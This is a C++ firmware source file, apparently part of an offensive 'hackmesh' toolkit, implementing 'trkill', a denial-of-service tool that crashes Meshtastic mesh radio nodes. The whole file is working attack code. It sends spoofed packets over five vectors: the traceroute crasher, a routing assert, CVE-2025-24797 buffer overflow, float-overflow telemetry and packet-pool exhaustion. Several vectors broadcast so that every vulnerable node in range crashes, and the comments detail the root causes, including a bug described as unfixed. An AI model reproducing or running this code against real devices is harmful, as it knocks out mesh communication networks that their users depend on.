#include "trkill.h"

#include <Arduino.h>
#include <esp_random.h>
#include <string.h>

#include <pb_decode.h>
#include <pb_encode.h>

#include "api.h"
#include "control.h"
#include "config.h"
#include "frame.h"
#include "hackmesh.pb.h"
#include "hm_log.h"
#include "meshpkt.h"
#include "meshtastic/telemetry.pb.h"

namespace hm {

static TraceCrash *s_inst = nullptr;

void TraceCrash::begin(PacketBus &bus, Api &api) {
  bus_ = &bus;
  s_inst = this;

  // CONTROL/END stops us, like the other repeating tools.
  bus.subscribe([this](const Frame &f) {
    if (f.kind == Frame::CONTROL && f.level == CTRL_END) {
      active_ = false;
      logf("trkill: stopped by CONTROL/END");
    }
  });

  api.post("/api/tools/trkill", [](Req &req, Res &res) {
    controlPostBody(CMD_TRACECRASH, (const uint8_t *)req.body().c_str(), req.body().length());
    res.status(202, "queued");
  });
}

void TraceCrash::applyCmd(const uint8_t *data, size_t len) {
  hackmesh_TraceCrash cmd = hackmesh_TraceCrash_init_zero;
  pb_istream_t is = pb_istream_from_buffer(data, len);
  if (!pb_decode(&is, hackmesh_TraceCrash_fields, &cmd)) {
    logf("trkill: bad protobuf");
    return;
  }
  if (cmd.stop) {
    active_ = false;
    logf("trkill: stop");
    return;
  }
  if (!cmd.target) {  // no victim => nothing to aim at
    logf("trkill: no target");
    return;
  }
  target_ = cmd.target;
  baseFrom_ = cmd.from;
  randomFrom_ = (cmd.from == 0);
  // Crash-vector checkboxes; both unset = traceroute only (the classic).
  vecT_ = cmd.traceroute;
  vecR_ = cmd.routing;
  vecU_ = cmd.union_overflow;
  vecTel_ = cmd.telemetry_float;
  vecPool_ = cmd.pool_exhaust;
  if (!vecT_ && !vecR_ && !vecU_ && !vecTel_ && !vecPool_) vecT_ = true;
  cur_ = 0;
  poolSub_ = 0;
  channel_ = cmd.channel ? (uint8_t)cmd.channel : 0x08;
  keyLen_ = cmd.key.size > sizeof(key_) ? sizeof(key_) : cmd.key.size;
  memcpy(key_, cmd.key.bytes, keyLen_);
  count_ = cmd.count;
  interval_ = cmd.interval_ms ? (int)cmd.interval_ms : 500;
  active_ = true;
  last_ = 0;  // fire on the next tick
  logf("trkill: start target=0x%08x from=%s ch=0x%02x count=%d interval=%d vectors=%s%s%s%s%s%s%s%s%s", target_,
       randomFrom_ ? "random" : "pinned", channel_, count_, interval_,
       vecT_ ? "traceroute" : "", (vecT_ && (vecR_ || vecU_ || vecTel_ || vecPool_)) ? "+" : "",
       vecR_ ? "routing" : "", (vecR_ && (vecU_ || vecTel_ || vecPool_)) ? "+" : "",
       vecU_ ? "union" : "", (vecU_ && (vecTel_ || vecPool_)) ? "+" : "",
       vecTel_ ? "telemetry" : "", (vecTel_ && vecPool_) ? "+" : "", vecPool_ ? "pool" : "");
}

void TraceCrash::tick() {
  if (!active_ || !bus_) return;
  uint32_t now = millis();
  if (now - last_ < (uint32_t)interval_) return;
  last_ = now;
  // An unknown source is the whole point (the victim can't route the reply back
  // and wedges). Random high-bit id => never 0, never a node it knows.
  uint32_t from = randomFrom_ ? (esp_random() | 0x80000000u) : baseFrom_;
  // Round-robin over the enabled crash vectors, one packet per interval.
  int n = (vecT_ ? 1 : 0) + (vecR_ ? 1 : 0) + (vecU_ ? 1 : 0) + (vecTel_ ? 1 : 0) + (vecPool_ ? 1 : 0);
  int pick = cur_++ % n;
  if (vecT_ && pick-- == 0) fireOne(from);
  else if (vecR_ && pick-- == 0) fireRouting(from);
  else if (vecU_ && pick-- == 0) fireUnionOverflow(from);
  else if (vecTel_ && pick-- == 0) fireTelemetryFloat(from);
  else if (vecPool_ && pick-- == 0) firePoolExhaust(from);
  if (count_ > 0 && --count_ == 0) active_ = false;
}

void TraceCrash::fireOne(uint32_t from) {
  // The minimal traceroute REQUEST, byte-for-byte the confirmed crasher:
  // Data{portnum=TRACEROUTE_APP(70), want_response=true} with NO inner
  // RouteDiscovery payload and NO bitfield (meshSendPacket encodes `08 46 18 01`).
  // Header: hop_start == hop_limit (getHopsAway == 0 on the victim, so it never
  // inserts unknown hops), want_ack=0, next_hop/relay_node zeroed.
  MeshSendOpts o;
  o.to = target_;
  o.from = from;
  o.channel = channel_;
  o.key = key_;
  o.keyLen = keyLen_;
  o.portnum = 70;          // TRACEROUTE_APP
  o.wantResponse = true;   // makes the victim build+send a reply
  meshSendPacket(bus_, o);
}

void TraceCrash::fireRouting(uint32_t from) {
  // GHSA-4q84-546j-3mf5: Data{portnum=ROUTING_APP(5), want_response=true}
  // carrying Routing{error_reason=NO_RESPONSE(8)} (bytes `18 08`). On firmware
  // before dc100e4d3 (2025-03-16) RoutingModule::allocReply() hits assert(0)
  // for portnum==ROUTING_APP with want_response set. Reproduced in the fuzz
  // harness at 1640fb105; broadcast reaches every vulnerable node in range.
  static const uint8_t pl[2] = {0x18, 0x08};
  MeshSendOpts o;
  o.to = target_;
  o.from = from;
  o.channel = channel_;
  o.key = key_;
  o.keyLen = keyLen_;
  o.portnum = 5;           // ROUTING_APP
  o.payload = pl;
  o.payloadLen = sizeof(pl);
  o.wantResponse = true;   // triggers the allocReply() assert
  meshSendPacket(bus_, o);
}

void TraceCrash::fireUnionOverflow(uint32_t from) {
  // CVE-2025-24797 (fw < 2.6.2, fixed by dc100e4d3). The plaintext decodes as
  // Data{portnum=10320} then FAILS on the stray 0xFF: pb_decode writes portnum
  // into the decoded/encrypted union (overlapping encrypted.size) and returns
  // false, so which_payload_variant stays encrypted_tag with a corrupted size.
  // When the victim rebroadcasts, RadioInterface::beginSending does
  // memcpy(radioBuffer.payload /*240B*/, p->encrypted.bytes, 10320) -> overflow
  // past the radio buffer (PoC: Alainx277/CVE-2025-24797). Broadcast-only:
  // the crash is on the victim's own rebroadcast path, so a DM would not do it.
  // Needs hops so the victim forwards: hop 3/3.
  static const uint8_t pl[4] = {0x08, 0x90, 0x51, 0xff};  // portnum=10320, stray
  MeshSendOpts o;
  o.to = 0xFFFFFFFFu;      // broadcast — every vulnerable neighbor crashes
  o.from = from;
  o.channel = channel_;
  o.key = key_;
  o.keyLen = keyLen_;
  o.payload = pl;
  o.payloadLen = sizeof(pl);
  o.rawData = true;        // verbatim Data plaintext (malformed on purpose)
  o.hop = 3;
  meshSendPacket(bus_, o);
}

void TraceCrash::fireTelemetryFloat(uint32_t from) {
  // Two bug classes, one packet shape (telemetry metrics at ~FLT_MAX):
  //  - upstream #10862 (fixed only on 2.8-dev): the OLED render path formats
  //    received floats via String(float) = dtostrf into a fixed char[33] on
  //    nRF52/RP2040/STM32 (~41 chars near FLT_MAX) -> stack overflow.
  //  - the RX path logs every received metric with LOG_INFO %f (default
  //    DEBUG_PORT, no config) -> newlib dtoa stdio-lock wedge on single-core
  //    ESP32, same class as the traceroute crash; huge values = widest window.
  // Cycle ALL variants so every %f RX path gets hit: environment, air
  // quality, power, health — each has its own "Received from" float logging
  // (EnvironmentTelemetry/AirQualityTelemetry/PowerTelemetry/
  // HealthTelemetry.cpp). Broadcast: any rendering or logging node dies.
  const float BIG = 3.4e38f;  // just under FLT_MAX
  meshtastic_Telemetry t = meshtastic_Telemetry_init_zero;
  t.time = 1;
  switch (telSub_++ % 4) {
  case 0: {  // environment_metrics — ~15 %f on the RX log
    t.which_variant = meshtastic_Telemetry_environment_metrics_tag;
    meshtastic_EnvironmentMetrics &m = t.variant.environment_metrics;
    m.has_temperature = m.has_relative_humidity = m.has_barometric_pressure = true;
    m.has_gas_resistance = m.has_voltage = m.has_current = true;
    m.has_iaq = m.has_distance = m.has_lux = m.has_uv_lux = true;
    m.temperature = m.relative_humidity = m.barometric_pressure = BIG;
    m.gas_resistance = m.voltage = m.current = BIG;
    m.distance = m.lux = m.uv_lux = BIG;
    m.iaq = 65535;  // uint16 — only the floats hit the bug
    break; }
  case 1: {  // air_quality_metrics — CO2/HCHO/PM float logging + render
    t.which_variant = meshtastic_Telemetry_air_quality_metrics_tag;
    meshtastic_AirQualityMetrics &m = t.variant.air_quality_metrics;
    m.has_co2_temperature = m.has_co2_humidity = true;
    m.has_form_formaldehyde = m.has_form_humidity = m.has_form_temperature = true;
    m.has_pm_temperature = m.has_pm_humidity = m.has_pm_voc_idx = true;
    m.co2_temperature = m.co2_humidity = BIG;
    m.form_formaldehyde = m.form_humidity = m.form_temperature = BIG;
    m.pm_temperature = m.pm_humidity = m.pm_voc_idx = BIG;
    break; }
  case 2: {  // power_metrics — ch1..ch3 voltage/current float logging
    t.which_variant = meshtastic_Telemetry_power_metrics_tag;
    meshtastic_PowerMetrics &m = t.variant.power_metrics;
    m.has_ch1_voltage = m.has_ch1_current = true;
    m.has_ch2_voltage = m.has_ch2_current = true;
    m.has_ch3_voltage = m.has_ch3_current = true;
    m.ch1_voltage = m.ch1_current = BIG;
    m.ch2_voltage = m.ch2_current = BIG;
    m.ch3_voltage = m.ch3_current = BIG;
    break; }
  default: {  // health_metrics — body temperature float logging
    t.which_variant = meshtastic_Telemetry_health_metrics_tag;
    meshtastic_HealthMetrics &m = t.variant.health_metrics;
    m.has_temperature = true;
    m.temperature = BIG;
    break; }
  }
  uint8_t pl[128];
  pb_ostream_t os = pb_ostream_from_buffer(pl, sizeof(pl));
  if (!pb_encode(&os, meshtastic_Telemetry_fields, &t)) return;
  MeshSendOpts o;
  o.to = 0xFFFFFFFFu;      // broadcast — every rendering node is a victim
  o.from = from;
  o.channel = channel_;
  o.key = key_;
  o.keyLen = keyLen_;
  o.portnum = 67;          // TELEMETRY_APP
  o.payload = pl;
  o.payloadLen = os.bytes_written;
  o.hop = 3;
  meshSendPacket(bus_, o);
}

void TraceCrash::firePoolExhaust(uint32_t from) {
  // Flood-assisted pool exhaustion (code audit 2026-08, no upstream fix).
  // The victim's static packet pool (46-70 entries on nRF52/RP2040/ESP32-no-
  // PSRAM) returns NULL when drained, and the RX/relay/ack paths deref it
  // unchecked (RadioLibInterface:591, NextHopRouter:148/35, Router:210,
  // MeshService:114, NodeInfoModule:63). Two packet shapes alternate:
  //  - PIN (4/5): DM to a fake third party with next_hop=victim and hops left.
  //    The victim relays it and parks a PendingPacket in its retransmission
  //    map (~4-12 s each, one per distinct from/id — unique every tick).
  //  - TRIGGER (1/5): want_ack DM to the victim itself, forcing the ack path's
  //    allocAckNak -> allocForSending -> allocZeroed() deref. Once the pool is
  //    dry, every pin is also a trigger (the RX alloc derefs first).
  //
  // (A "LEAK" shape was tried and REJECTED: the p_encrypted recursive-overwrite
  // leak, 87f1f9d34, needs a synchronous BROADCAST reply to re-enter
  // handleReceived — all RF module replies are unicast DMs via setReplyTo, so
  // the leak is API/phone-side only. Differential ASan test at v2.7.15: 10x
  // want_response NodeInfo vs 10x without — identical constant 32 B startup
  // leak, no per-packet growth. See docs/traceroute-crash.md.)
  MeshSendOpts o;
  o.from = from;
  o.channel = channel_;
  o.key = key_;
  o.keyLen = keyLen_;
  o.hop = 3;
  static const char txt[] = "pin";
  o.payload = (const uint8_t *)txt;
  o.payloadLen = 3;
  o.portnum = 1;             // TEXT_MESSAGE_APP
  if (poolSub_++ % 5 == 4) { // TRIGGER: ack-generating DM at the victim
    o.to = target_;
    o.wantAck = true;
  } else {                   // PIN: relay-through-the-victim DM
    o.to = 0xDEADBEEFu;      // fake third party (never acks -> entry stays)
    o.nextHop = (uint8_t)target_;  // low byte of the victim's id
  }
  meshSendPacket(bus_, o);
}

bool traceCrashRunning() { return s_inst && s_inst->running(); }

}  // namespace hm
